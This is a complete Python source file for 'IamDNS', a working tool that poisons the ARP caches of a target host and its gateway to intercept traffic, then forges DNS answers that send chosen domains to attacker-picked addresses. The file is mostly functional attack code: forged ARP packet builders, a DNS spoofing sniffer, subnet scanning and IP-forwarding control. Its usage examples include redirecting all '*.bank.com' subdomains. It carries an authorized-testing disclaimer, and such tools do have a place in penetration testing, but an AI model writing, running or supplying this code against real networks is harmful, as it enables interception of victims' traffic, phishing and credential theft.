#!/usr/bin/env python3
"""
IamDNS - Python-based DNS Spoofing & ARP Poisoning Tool
========================================================
A modular, multi-threaded tool for performing DNS spoofing attacks via
ARP poisoning (MITM) using the Scapy packet manipulation library.

Author   : IamDNS Project
License  : MIT (for educational / authorized testing only)
Requires : Python 3.8+, Scapy, netifaces, tabulate
Platform : Linux (primary), macOS, Windows (limited)

DISCLAIMER
----------
This tool is intended SOLELY for authorized penetration testing,
CTF challenges, and network research on systems you OWN or have
explicit written permission to test. Unauthorized use may violate
local, national, or international laws. The authors accept no
liability for misuse.

Usage examples
--------------
  # Basic poisoning with DNS spoof inline:
  sudo python3 iamDNS.py -i eth0 -t 192.168.1.50 -g 192.168.1.1 \
      --spoof example.com=10.0.0.1

  # Load DNS rules from file and scan the network first:
  sudo python3 iamDNS.py -i eth0 --scan --rules dns_rules.txt -v

  # Use a JSON/INI config file:
  sudo python3 iamDNS.py --config config.ini
"""

# ---------------------------------------------------------------------------
# Standard-library imports
# ---------------------------------------------------------------------------
import argparse
import configparser
import ipaddress
import json
import logging
import os
import platform
import queue
import re
import signal
import socket
import sys
import threading
import time
from collections import defaultdict
from datetime import datetime
from pathlib import Path
from typing import Dict, List, Optional, Tuple

# ---------------------------------------------------------------------------
# Third-party imports (validated at start-up)
# ---------------------------------------------------------------------------
try:
    import netifaces
except ImportError:
    netifaces = None  # graceful degradation for some helpers

try:
    from tabulate import tabulate
except ImportError:
    tabulate = None

try:
    from scapy.all import (
        ARP,
        DNS,
        DNSQR,
        DNSRR,
        Ether,
        IP,
        UDP,
        conf,
        get_if_hwaddr,
        get_if_list,
        sendp,
        sniff,
        srp,
        wrpcap,
    )
    from scapy.layers.inet import ICMP
except ImportError:
    print(
        "[FATAL] Scapy is not installed. Install it with:\n"
        "        pip install scapy\n"
        "Exiting."
    )
    sys.exit(1)

# ---------------------------------------------------------------------------
# Module-level logger  (handlers added later based on CLI flags)
# ---------------------------------------------------------------------------
logger = logging.getLogger("IamDNS")

# ---------------------------------------------------------------------------
# ANSI colour helpers
# ---------------------------------------------------------------------------
_COLOURS = {
    "RESET": "\033[0m",
    "RED": "\033[91m",
    "GREEN": "\033[92m",
    "YELLOW": "\033[93m",
    "CYAN": "\033[96m",
    "BOLD": "\033[1m",
    "MAGENTA": "\033[95m",
    "WHITE": "\033[97m",
    "DIM": "\033[2m",
}
_NO_COLOUR = platform.system() == "Windows"


def _c(text: str, colour: str) -> str:
    """Wrap *text* with an ANSI colour code if the terminal supports it."""
    if _NO_COLOUR or not sys.stdout.isatty():
        return text
    return f"{_COLOURS.get(colour, '')}{text}{_COLOURS['RESET']}"


def _banner() -> str:
    return f"""
{_c(' ___               ____  _   _ ____  ', 'CYAN')}
{_c('|_ _| __ _ _ __ |  _ \\| \\ | / ___| ', 'CYAN')}
{_c(' | | / _` | \'_ \\| | | |  \\| \\___ \\ ', 'CYAN')}
{_c(' | || (_| | | | | |_| | |\\  |___) |', 'CYAN')}
{_c('|___|\\__,_|_| |_|____/|_| \\_|____/ ', 'CYAN')}
{_c('  DNS Spoofing & ARP Poisoning Suite', 'YELLOW')}
{_c('  ── For authorized testing only ──', 'DIM')}
"""


# ===========================================================================
# Section 1 – Privilege & Platform Checks
# ===========================================================================

def check_privileges() -> None:
    """Abort if the process is not running with root/Administrator rights."""
    is_root = False
    if platform.system() in ("Linux", "Darwin"):
        is_root = os.geteuid() == 0
    elif platform.system() == "Windows":
        try:
            import ctypes
            is_root = ctypes.windll.shell32.IsUserAnAdmin() != 0
        except Exception:
            pass
    if not is_root:
        logger.error(
            "IamDNS requires root / Administrator privileges for raw-socket access."
        )
        sys.exit(1)


def check_ip_forwarding(iface: str) -> bool:
    """
    Check and, if needed, enable IP forwarding on Linux.
    Returns True if forwarding is (now) active.
    """
    if platform.system() != "Linux":
        logger.warning(
            "IP-forwarding check only implemented for Linux. "
            "Please enable it manually on macOS (sysctl -w net.inet.ip.forwarding=1) "
            "or Windows (Routing & Remote Access)."
        )
        return True

    proc_path = "/proc/sys/net/ipv4/ip_forward"
    try:
        with open(proc_path) as fh:
            enabled = fh.read().strip() == "1"
        if not enabled:
            with open(proc_path, "w") as fh:
                fh.write("1")
            logger.info("IP forwarding enabled.")
        return True
    except PermissionError:
        logger.error("Cannot write to %s – are you root?", proc_path)
        return False
    except FileNotFoundError:
        logger.warning("Cannot determine IP-forwarding status (not Linux?).")
        return True


def disable_ip_forwarding() -> None:
    """Disable IP forwarding (restore to off) on Linux."""
    if platform.system() != "Linux":
        return
    proc_path = "/proc/sys/net/ipv4/ip_forward"
    try:
        with open(proc_path, "w") as fh:
            fh.write("0")
        logger.info("IP forwarding disabled (restored).")
    except Exception as exc:
        logger.warning("Could not disable IP forwarding: %s", exc)


# ===========================================================================
# Section 2 – Input Validation
# ===========================================================================

def validate_ip(addr: str) -> str:
    """Return *addr* if it is a valid IPv4 address, otherwise raise ValueError."""
    try:
        ipaddress.IPv4Address(addr)
        return addr
    except ipaddress.AddressValueError:
        raise ValueError(f"Invalid IPv4 address: {addr!r}")


def validate_interface(iface: str) -> str:
    """Return *iface* if it exists on the system, otherwise raise ValueError."""
    available = get_if_list()
    if iface not in available:
        raise ValueError(
            f"Interface {iface!r} not found. "
            f"Available interfaces: {', '.join(available)}"
        )
    return iface


def validate_domain(domain: str) -> str:
    """
    Minimal domain / pattern validation.
    Allows '*' as a wildcard prefix (e.g. *.example.com).
    """
    pattern = r"^(\*\.)?([a-zA-Z0-9]([a-zA-Z0-9\-]{0,61}[a-zA-Z0-9])?\.)+[a-zA-Z]{2,}$"
    if not re.match(pattern, domain):
        raise ValueError(f"Invalid domain / pattern: {domain!r}")
    return domain.lower()


def parse_dns_rules(raw: List[str]) -> Dict[str, str]:
    """
    Parse a list of 'domain=ip' strings into a {domain: ip} dict.
    Both plain domains ('example.com') and wildcard prefixes ('*.example.com')
    are accepted.
    """
    rules: Dict[str, str] = {}
    for entry in raw:
        entry = entry.strip()
        if not entry or entry.startswith("#"):
            continue
        if "=" not in entry:
            raise ValueError(f"DNS rule must be 'domain=ip', got: {entry!r}")
        domain, _, ip = entry.partition("=")
        domain = validate_domain(domain.strip())
        ip = validate_ip(ip.strip())
        rules[domain] = ip
        logger.debug("DNS rule loaded: %s → %s", domain, ip)
    return rules


def load_rules_file(path: str) -> Dict[str, str]:
    """Load DNS rules from a text file (one 'domain=ip' per line)."""
    p = Path(path)
    if not p.exists():
        raise FileNotFoundError(f"Rules file not found: {path}")
    lines = p.read_text().splitlines()
    return parse_dns_rules(lines)


# ===========================================================================
# Section 3 – Network Utilities
# ===========================================================================

def get_mac(ip: str, iface: str, timeout: int = 4, retries: int = 2) -> Optional[str]:
    """
    Resolve an IPv4 address to a MAC address via ARP with retries.
    Returns None on timeout / failure.
    """
    for i in range(retries):
        arp_req = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip)
        answered, _ = srp(arp_req, iface=iface, timeout=timeout, verbose=False)
        if answered:
            return answered[0][1].hwsrc
        if i < retries - 1:
            logger.debug("ARP resolution for %s timed out, retrying... (%d/%d)", ip, i+1, retries)
            time.sleep(0.5)
    return None


def get_local_ip(iface: str) -> Optional[str]:
    """Return the primary IPv4 address bound to *iface*."""
    if netifaces:
        addrs = netifaces.ifaddresses(iface)
        inet = addrs.get(netifaces.AF_INET)
        if inet:
            return inet[0]["addr"]
    # Fallback via Scapy conf
    from scapy.all import get_if_addr
    return get_if_addr(iface) or None


def scan_network(iface: str, cidr: str, timeout: int = 5) -> List[Dict]:
    """
    Perform an ARP sweep over *cidr* and return a list of discovered hosts.
    Each entry is {'ip': str, 'mac': str}.
    """
    logger.info("Scanning network %s on interface %s …", cidr, iface)
    arp_req = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=cidr)
    # We use a longer timeout and multiple packets for better coverage
    answered, _ = srp(arp_req, iface=iface, timeout=timeout, verbose=False)
    hosts = [{"ip": rcv.psrc, "mac": rcv.hwsrc} for _, rcv in answered]
    
    # Remove duplicates (can happen with some networking bridges)
    unique_hosts = {h["ip"]: h for h in hosts}.values()
    hosts = sorted(list(unique_hosts), key=lambda h: socket.inet_aton(h["ip"]))
    
    logger.info("Scan complete – %d host(s) found.", len(hosts))
    return hosts


def detect_gateway(iface: str) -> Optional[str]:
    """Try to detect the default gateway IP for *iface*."""
    if netifaces:
        gws = netifaces.gateways()
        default = gws.get("default", {}).get(netifaces.AF_INET)
        if default:
            return default[0]
    # Fallback: parse /proc/net/route on Linux
    try:
        with open("/proc/net/route") as fh:
            for line in fh.readlines()[1:]:
                parts = line.split()
                if parts[0] == iface and parts[1] == "00000000":
                    gw_hex = parts[2]
                    gw_int = int(gw_hex, 16)
                    return socket.inet_ntoa(gw_int.to_bytes(4, "little"))
    except Exception:
        pass
    return None


# ===========================================================================
# Section 4 – Statistics Tracker
# ===========================================================================

class Stats:
    """Thread-safe counters for live monitoring."""

    def __init__(self) -> None:
        self._lock = threading.Lock()
        self.arp_sent: int = 0
        self.dns_intercepted: int = 0
        self.dns_spoofed: int = 0
        self.dns_forwarded: int = 0
        self.start_time: float = time.time()
        self.spoofed_domains: Dict[str, int] = defaultdict(int)

    def bump(self, key: str, domain: Optional[str] = None) -> None:
        with self._lock:
            cur = getattr(self, key, None)
            if cur is not None:
                setattr(self, key, cur + 1)
            if domain:
                self.spoofed_domains[domain] += 1

    def snapshot(self) -> Dict:
        with self._lock:
            elapsed = time.time() - self.start_time
            return {
                "elapsed_s": round(elapsed, 1),
                "arp_sent": self.arp_sent,
                "dns_intercepted": self.dns_intercepted,
                "dns_spoofed": self.dns_spoofed,
                "dns_forwarded": self.dns_forwarded,
                "top_domains": dict(
                    sorted(
                        self.spoofed_domains.items(), key=lambda x: x[1], reverse=True
                    )[:10]
                ),
            }


# ===========================================================================
# Section 5 – ARP Poisoner
# ===========================================================================

class ARPPoisoner:
    """
    Sends forged ARP reply packets to poison the ARP caches of both the
    target and the gateway, positioning the attacker as the MITM relay.

    Packet flow after poisoning:
        Target  →  attacker  →  gateway  →  Internet
        Internet →  gateway  →  attacker  →  target
    """

    def __init__(
        self,
        iface: str,
        target_ip: str,
        gateway_ip: str,
        interval: float = 2.0,
        stats: Optional[Stats] = None,
    ) -> None:
        self.iface = iface
        self.target_ip = target_ip
        self.gateway_ip = gateway_ip
        self.interval = interval
        self.stats = stats or Stats()

        self._stop_event = threading.Event()
        self._thread: Optional[threading.Thread] = None

        # Resolve MACs once at init
        logger.info("Resolving target MAC (%s) …", target_ip)
        self.target_mac = get_mac(target_ip, iface)
        if not self.target_mac:
            raise RuntimeError(
                f"Could not resolve MAC for target {target_ip}. "
                "Is the host online and on the same subnet?"
            )

        logger.info("Resolving gateway MAC (%s) …", gateway_ip)
        self.gateway_mac = get_mac(gateway_ip, iface)
        if not self.gateway_mac:
            raise RuntimeError(
                f"Could not resolve MAC for gateway {gateway_ip}."
            )

        self.attacker_mac = get_if_hwaddr(iface)
        logger.info(
            "ARP Poisoner ready │ target=%s (%s) │ gateway=%s (%s) │ attacker=%s",
            target_ip, self.target_mac,
            gateway_ip, self.gateway_mac,
            self.attacker_mac,
        )

    # ------------------------------------------------------------------
    # Internal helpers
    # ------------------------------------------------------------------

    def _poison_packet_to_target(self) -> Ether:
        """Tells target: 'gateway IP is at MY MAC'."""
        return Ether(dst=self.target_mac) / ARP(
            op=2,
            pdst=self.target_ip,
            hwdst=self.target_mac,
            psrc=self.gateway_ip,
            hwsrc=self.attacker_mac,
        )

    def _poison_packet_to_gateway(self) -> Ether:
        """Tells gateway: 'target IP is at MY MAC'."""
        return Ether(dst=self.gateway_mac) / ARP(
            op=2,
            pdst=self.gateway_ip,
            hwdst=self.gateway_mac,
            psrc=self.target_ip,
            hwsrc=self.attacker_mac,
        )

    def _restore_packet_for_target(self) -> Ether:
        """Restores target ARP: 'gateway IP is at gateway MAC'."""
        return Ether(dst=self.target_mac) / ARP(
            op=2,
            pdst=self.target_ip,
            hwdst=self.target_mac,
            psrc=self.gateway_ip,
            hwsrc=self.gateway_mac,
        )

    def _restore_packet_for_gateway(self) -> Ether:
        """Restores gateway ARP: 'target IP is at target MAC'."""
        return Ether(dst=self.gateway_mac) / ARP(
            op=2,
            pdst=self.gateway_ip,
            hwdst=self.gateway_mac,
            psrc=self.target_ip,
            hwsrc=self.target_mac,
        )

    # ------------------------------------------------------------------
    # Public API
    # ------------------------------------------------------------------

    def _run(self) -> None:
        """Main poisoning loop (runs in its own thread)."""
        logger.info(
            "ARP poisoning started (interval=%.1fs). "
            "Press Ctrl-C to stop and restore.",
            self.interval,
        )
        while not self._stop_event.is_set():
            try:
                sendp(
                    [
                        self._poison_packet_to_target(),
                        self._poison_packet_to_gateway(),
                    ],
                    iface=self.iface,
                    verbose=False,
                )
                self.stats.bump("arp_sent")
                self.stats.bump("arp_sent")
                logger.debug(
                    "ARP poison packets sent (total: %d)",
                    self.stats.arp_sent,
                )
            except Exception as exc:
                logger.error("Error while sending ARP packet: %s", exc)
            self._stop_event.wait(self.interval)

    def start(self) -> None:
        self._thread = threading.Thread(
            target=self._run, name="arp-poisoner", daemon=True
        )
        self._thread.start()

    def stop(self) -> None:
        self._stop_event.set()
        if self._thread:
            self._thread.join(timeout=5)

    def restore(self, count: int = 5) -> None:
        """Send gratuitous ARP replies to restore the original ARP tables."""
        logger.info("Restoring ARP tables …")
        for _ in range(count):
            sendp(
                [
                    self._restore_packet_for_target(),
                    self._restore_packet_for_gateway(),
                ],
                iface=self.iface,
                verbose=False,
            )
            time.sleep(0.2)
        logger.info("ARP tables restored.")


# ===========================================================================
# Section 6 – DNS Spoofer
# ===========================================================================

class DNSSpoofer:
    """
    Sniffs DNS query packets arriving on *iface* and injects spoofed DNS
    responses for configured domains.  Non-matching queries are forwarded
    transparently via the packet forwarding thread.
    """

    def __init__(
        self,
        iface: str,
        target_ip: str,
        dns_rules: Dict[str, str],
        verbose: bool = False,
        pcap_out: Optional[str] = None,
        stats: Optional[Stats] = None,
    ) -> None:
        self.iface = iface
        self.target_ip = target_ip
        self.dns_rules = dns_rules  # {domain_pattern: spoofed_ip}
        self.verbose = verbose
        self.pcap_out = pcap_out
        self.stats = stats or Stats()

        self._stop_event = threading.Event()
        self._thread: Optional[threading.Thread] = None
        self._pcap_buffer: List = []

        self.attacker_mac = get_if_hwaddr(iface)
        self.local_ip = get_local_ip(iface)

    # ------------------------------------------------------------------
    # Domain matching
    # ------------------------------------------------------------------

    def _match_rule(self, queried: str) -> Optional[str]:
        """
        Return the spoofed IP if *queried* matches any configured rule.
        Supports exact matches and wildcard prefix (*.example.com).
        """
        queried = queried.rstrip(".").lower()
        # Exact match
        if queried in self.dns_rules:
            return self.dns_rules[queried]
        # Wildcard match (*.example.com matches sub.example.com)
        for pattern, ip in self.dns_rules.items():
            if pattern.startswith("*."):
                suffix = pattern[2:]  # strip '*.'
                if queried.endswith("." + suffix) or queried == suffix:
                    return ip
        return None

    # ------------------------------------------------------------------
    # Packet handler
    # ------------------------------------------------------------------

    def _handle_packet(self, pkt) -> None:
        """Called by Scapy's sniff() for every captured packet."""
        # Only process DNS queries
        if not (pkt.haslayer(DNS) and pkt[DNS].qr == 0):
            return
        if not pkt.haslayer(DNSQR):
            return

        queried_name = pkt[DNSQR].qname.decode("utf-8", errors="replace")
        spoofed_ip = self._match_rule(queried_name)

        self.stats.bump("dns_intercepted")

        if spoofed_ip:
            self._send_spoof_response(pkt, queried_name, spoofed_ip)
        else:
            self.stats.bump("dns_forwarded")
            if self.verbose:
                logger.debug(
                    "DNS FORWARD  │ %s → (passthrough)",
                    queried_name.rstrip("."),
                )

    def _send_spoof_response(self, pkt, queried_name: str, spoofed_ip: str) -> None:
        """Craft and inject a forged DNS A-record response."""
        clean_name = queried_name.rstrip(".")
        try:
            spoof_pkt = (
                Ether(src=self.attacker_mac, dst=pkt[Ether].src)
                / IP(src=pkt[IP].dst, dst=pkt[IP].src)
                / UDP(sport=pkt[UDP].dport, dport=pkt[UDP].sport)
                / DNS(
                    id=pkt[DNS].id,
                    qr=1,          # response
                    aa=1,          # authoritative
                    qd=pkt[DNS].qd,
                    an=DNSRR(
                        rrname=pkt[DNSQR].qname,
                        type="A",
                        ttl=300,
                        rdata=spoofed_ip,
                    ),
                )
            )
            sendp(spoof_pkt, iface=self.iface, verbose=False)
            self.stats.bump("dns_spoofed", domain=clean_name)

            if self.pcap_out:
                self._pcap_buffer.append(spoof_pkt)

            ts = datetime.now().strftime("%H:%M:%S")
            indicator = _c("✗ SPOOF", "RED")
            logger.info(
                "[%s] %s │ %-40s → %s (src=%s)",
                ts, indicator,
                clean_name, spoofed_ip,
                pkt[IP].src,
            )
        except Exception as exc:
            logger.error("Failed to send spoof packet: %s", exc)

    # ------------------------------------------------------------------
    # Thread management
    # ------------------------------------------------------------------

    def _bpf_filter(self) -> str:
        """BPF filter: capture UDP/53 from target only."""
        return f"src host {self.target_ip} and udp port 53"

    def _run(self) -> None:
        logger.info(
            "DNS spoofer listening on %s (filter: %s) …",
            self.iface, self._bpf_filter(),
        )
        sniff(
            iface=self.iface,
            filter=self._bpf_filter(),
            prn=self._handle_packet,
            store=False,
            stop_filter=lambda _: self._stop_event.is_set(),
        )

    def start(self) -> None:
        self._thread = threading.Thread(
            target=self._run, name="dns-spoofer", daemon=True
        )
        self._thread.start()

    def stop(self) -> None:
        self._stop_event.set()
        if self._thread:
            self._thread.join(timeout=5)
        if self.pcap_out and self._pcap_buffer:
            try:
                wrpcap(self.pcap_out, self._pcap_buffer)
                logger.info("Captured packets saved to %s", self.pcap_out)
            except Exception as exc:
                logger.error("Could not write pcap: %s", exc)


# ===========================================================================
# Section 7 – Status Reporter
# ===========================================================================

class StatusReporter:
    """
    Periodically prints a live statistics dashboard to stdout.
    """

    def __init__(self, stats: Stats, interval: float = 10.0) -> None:
        self.stats = stats
        self.interval = interval
        self._stop_event = threading.Event()
        self._thread: Optional[threading.Thread] = None

    def _report(self) -> None:
        snap = self.stats.snapshot()
        lines = [
            "",
            _c("── IamDNS Live Stats ──────────────────────────────", "CYAN"),
            f"  Uptime        : {snap['elapsed_s']}s",
            f"  ARP packets   : {_c(str(snap['arp_sent']), 'YELLOW')}",
            f"  DNS captured  : {snap['dns_intercepted']}",
            f"  DNS spoofed   : {_c(str(snap['dns_spoofed']), 'RED')}",
            f"  DNS forwarded : {snap['dns_forwarded']}",
        ]
        if snap["top_domains"]:
            lines.append(_c("  Top spoofed domains:", "MAGENTA"))
            for domain, cnt in snap["top_domains"].items():
                lines.append(f"    {domain:45s} {cnt:>5} hits")
        lines.append(_c("───────────────────────────────────────────────────", "CYAN"))
        print("\n".join(lines), flush=True)

    def _run(self) -> None:
        while not self._stop_event.is_set():
            self._stop_event.wait(self.interval)
            if not self._stop_event.is_set():
                self._report()

    def start(self) -> None:
        self._thread = threading.Thread(
            target=self._run, name="status-reporter", daemon=True
        )
        self._thread.start()

    def stop(self) -> None:
        self._stop_event.set()
        if self._thread:
            self._thread.join(timeout=3)
        self._report()   # final snapshot


# ===========================================================================
# Section 8 – Orchestrator
# ===========================================================================

class IamDNS:
    """
    Top-level orchestrator that wires together:
      ARPPoisoner → DNSSpoofer → StatusReporter
    and handles graceful shutdown.
    """

    def __init__(self, args: argparse.Namespace) -> None:
        self.args = args
        self.stats = Stats()

        self._poisoner: Optional[ARPPoisoner] = None
        self._spoofer: Optional[DNSSpoofer] = None
        self._reporter: Optional[StatusReporter] = None
        self._running = False

        # Register signal handlers for graceful shutdown
        signal.signal(signal.SIGINT, self._shutdown_handler)
        signal.signal(signal.SIGTERM, self._shutdown_handler)

    # ------------------------------------------------------------------
    # Set-up helpers
    # ------------------------------------------------------------------

    def _setup_logging(self) -> None:
        level = logging.DEBUG if self.args.verbose else logging.INFO
        fmt = "%(asctime)s [%(levelname)s] %(message)s"
        date_fmt = "%H:%M:%S"

        logger.setLevel(level)
        ch = logging.StreamHandler(sys.stdout)
        ch.setLevel(level)
        ch.setFormatter(logging.Formatter(fmt, datefmt=date_fmt))
        logger.addHandler(ch)

        if self.args.log_file:
            fh = logging.FileHandler(self.args.log_file)
            fh.setLevel(logging.DEBUG)
            fh.setFormatter(logging.Formatter(fmt, datefmt=date_fmt))
            logger.addHandler(fh)

    def _resolve_targets(self) -> Tuple[str, str]:
        """Validate / auto-detect target and gateway IPs."""
        iface = validate_interface(self.args.iface)

        if self.args.scan:
            local_ip = get_local_ip(iface)
            if not local_ip:
                raise RuntimeError("Cannot determine local IP for interface %s" % iface)
            network = ipaddress.IPv4Network(local_ip + "/24", strict=False)
            hosts = scan_network(iface, str(network))
            self._print_scan_results(hosts)
            if not self.args.target:
                raise ValueError(
                    "Provide --target after reviewing the scan results."
                )

        target = validate_ip(self.args.target)

        gateway = self.args.gateway
        if not gateway:
            gateway = detect_gateway(iface)
        if not gateway:
            raise RuntimeError(
                "Could not auto-detect gateway. Supply --gateway explicitly."
            )
        gateway = validate_ip(gateway)

        return target, gateway

    @staticmethod
    def _print_scan_results(hosts: List[Dict]) -> None:
        print()
        if tabulate:
            print(
                tabulate(
                    [(h["ip"], h["mac"]) for h in hosts],
                    headers=["IP Address", "MAC Address"],
                    tablefmt="fancy_grid",
                )
            )
        else:
            print(f"{'IP Address':<20}  {'MAC Address'}")
            print("-" * 40)
            for h in hosts:
                print(f"{h['ip']:<20}  {h['mac']}")
        print()

    def _build_dns_rules(self) -> Dict[str, str]:
        rules: Dict[str, str] = {}
        if self.args.rules:
            rules.update(load_rules_file(self.args.rules))
        if self.args.spoof:
            inline = parse_dns_rules(self.args.spoof)
            rules.update(inline)
        if not rules:
            logger.warning(
                "No DNS rules configured – all queries will be forwarded transparently."
            )
        else:
            logger.info("Loaded %d DNS spoof rule(s):", len(rules))
            for domain, ip in rules.items():
                logger.info("  %s  →  %s", domain, ip)
        return rules

    # ------------------------------------------------------------------
    # Life-cycle
    # ------------------------------------------------------------------

    def run(self) -> None:
        print(_banner())
        self._setup_logging()
        check_privileges()
        check_ip_forwarding(self.args.iface)

        try:
            target_ip, gateway_ip = self._resolve_targets()
            dns_rules = self._build_dns_rules()

            logger.info(
                _c("Starting IamDNS │ iface=%s │ target=%s │ gateway=%s",
                   "GREEN"),
                self.args.iface, target_ip, gateway_ip,
            )

            self._poisoner = ARPPoisoner(
                iface=self.args.iface,
                target_ip=target_ip,
                gateway_ip=gateway_ip,
                interval=self.args.arp_interval,
                stats=self.stats,
            )
            self._spoofer = DNSSpoofer(
                iface=self.args.iface,
                target_ip=target_ip,
                dns_rules=dns_rules,
                verbose=self.args.verbose,
                pcap_out=self.args.pcap,
                stats=self.stats,
            )
            self._reporter = StatusReporter(
                stats=self.stats,
                interval=self.args.stats_interval,
            )

            self._poisoner.start()
            self._spoofer.start()
            self._reporter.start()
            self._running = True

            logger.info(
                _c("All components running. Press Ctrl-C to stop.", "GREEN")
            )

            # Block main thread until shutdown is requested
            while self._running:
                time.sleep(0.5)

        except (ValueError, RuntimeError) as exc:
            logger.error("Setup error: %s", exc)
            sys.exit(1)
        except Exception as exc:
            logger.exception("Unexpected error: %s", exc)
            sys.exit(1)

    def _shutdown(self) -> None:
        if not self._running:
            return
        logger.info(_c("Shutting down IamDNS …", "YELLOW"))
        self._running = False

        if self._reporter:
            self._reporter.stop()
        if self._spoofer:
            self._spoofer.stop()
        if self._poisoner:
            self._poisoner.stop()
            self._poisoner.restore()

        if not self.args.no_restore_forward:
            disable_ip_forwarding()

        logger.info(_c("IamDNS stopped cleanly.", "GREEN"))

    def _shutdown_handler(self, signum, frame) -> None:  # noqa: ANN001
        self._shutdown()


# ===========================================================================
# Section 9 – Configuration File Support
# ===========================================================================

def load_config(path: str) -> argparse.Namespace:
    """
    Load settings from an INI-style configuration file and return an
    argparse.Namespace so it can be merged with CLI arguments.

    Expected format
    ---------------
    [iamDNS]
    iface          = eth0
    target         = 192.168.1.50
    gateway        = 192.168.1.1
    rules          = /path/to/dns_rules.txt
    spoof          = example.com=1.2.3.4, evil.org=5.6.7.8
    verbose        = true
    arp_interval   = 2.0
    stats_interval = 10.0
    pcap           = /tmp/iamDNS.pcap
    log_file       = /tmp/iamDNS.log
    """
    cfg = configparser.ConfigParser()
    cfg.read(path)
    section = "iamDNS"

    def _get(key, fallback=None):
        return cfg.get(section, key, fallback=fallback)

    def _getbool(key, fallback=False):
        return cfg.getboolean(section, key, fallback=fallback)

    def _getfloat(key, fallback=None):
        return cfg.getfloat(section, key, fallback=fallback)

    spoof_raw = _get("spoof", "")
    spoof_list = [s.strip() for s in spoof_raw.split(",") if s.strip()] if spoof_raw else []

    return argparse.Namespace(
        iface=_get("iface"),
        target=_get("target"),
        gateway=_get("gateway"),
        rules=_get("rules"),
        spoof=spoof_list,
        verbose=_getbool("verbose", False),
        scan=_getbool("scan", False),
        arp_interval=_getfloat("arp_interval", 2.0),
        stats_interval=_getfloat("stats_interval", 10.0),
        pcap=_get("pcap"),
        log_file=_get("log_file"),
        no_restore_forward=_getbool("no_restore_forward", False),
        config=path,
    )


# ===========================================================================
# Section 10 – CLI Argument Parser
# ===========================================================================

def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="iamDNS",
        description=(
            "IamDNS – DNS spoofing via ARP poisoning (MITM)\n"
            "For authorised penetration testing and research only."
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Basic — spoof a single domain inline:
  sudo python3 iamDNS.py -i eth0 -t 192.168.1.50 -g 192.168.1.1 \\
      --spoof example.com=10.10.10.1

  # Wildcard — redirect all subdomains of bank.com:
  sudo python3 iamDNS.py -i eth0 -t 192.168.1.50 \\
      --spoof '*.bank.com=192.168.1.99'

  # Load rules from file:
  sudo python3 iamDNS.py -i eth0 -t 192.168.1.50 --rules dns_rules.txt

  # Auto-scan, verbose, save pcap:
  sudo python3 iamDNS.py -i eth0 -t 192.168.1.50 --scan -v \\
      --pcap capture.pcap

  # Use config file:
  sudo python3 iamDNS.py --config config.ini
""",
    )

    # --- Config file ---
    parser.add_argument(
        "--config", metavar="FILE",
        help="Path to an INI-style configuration file (overrides defaults).",
    )

    # --- Core network args ---
    net = parser.add_argument_group("Network")
    net.add_argument("-i", "--iface", metavar="IFACE",
                     help="Network interface to use (e.g. eth0, wlan0).")
    net.add_argument("-t", "--target", metavar="IP",
                     help="Target host IP address.")
    net.add_argument("-g", "--gateway", metavar="IP",
                     help="Gateway IP address (auto-detected if omitted).")

    # --- DNS rules ---
    dns = parser.add_argument_group("DNS Spoofing Rules")
    dns.add_argument(
        "--spoof", metavar="DOMAIN=IP", nargs="+",
        help=(
            "One or more inline DNS spoof rules, e.g. "
            "--spoof example.com=10.0.0.1 '*.evil.com=10.0.0.2'"
        ),
    )
    dns.add_argument(
        "--rules", metavar="FILE",
        help="Path to a DNS rules file (one 'domain=ip' per line).",
    )

    # --- Behaviour ---
    beh = parser.add_argument_group("Behaviour")
    beh.add_argument(
        "--scan", action="store_true",
        help="Scan the local /24 subnet before starting and print discovered hosts.",
    )
    beh.add_argument(
        "--arp-interval", type=float, default=2.0, metavar="SECS",
        help="Seconds between ARP poison re-sends (default: 2.0).",
    )
    beh.add_argument(
        "--stats-interval", type=float, default=10.0, metavar="SECS",
        help="Seconds between live statistics printouts (default: 10).",
    )
    beh.add_argument(
        "--no-restore-forward", action="store_true",
        help="Do NOT disable IP forwarding when exiting (keeps routing active).",
    )

    # --- Output ---
    out = parser.add_argument_group("Output")
    out.add_argument("-v", "--verbose", action="store_true",
                     help="Enable verbose / debug output.")
    out.add_argument("--pcap", metavar="FILE",
                     help="Save spoofed packets to a pcap file.")
    out.add_argument("--log-file", metavar="FILE",
                     help="Write log output to a file in addition to stdout.")

    return parser


# ===========================================================================
# Section 11 – Entry Point
# ===========================================================================

def main() -> None:
    parser = build_parser()
    cli_args = parser.parse_args()

    # If a config file is provided, load it and merge with CLI (CLI wins)
    if cli_args.config:
        cfg_args = load_config(cli_args.config)
        # CLI non-default values take precedence
        for key, value in vars(cli_args).items():
            if value is not None and value is not False and value != []:
                setattr(cfg_args, key, value)
        args = cfg_args
    else:
        args = cli_args

    # Apply defaults for optional floats that may not have been set via config
    if not hasattr(args, "arp_interval") or args.arp_interval is None:
        args.arp_interval = 2.0
    if not hasattr(args, "stats_interval") or args.stats_interval is None:
        args.stats_interval = 10.0

    # Validate mandatory arguments
    if not args.iface:
        parser.error("--iface / -i is required.")
    if not args.target:
        parser.error("--target / -t is required.")

    engine = IamDNS(args)
    engine.run()


if __name__ == "__main__":
    main()
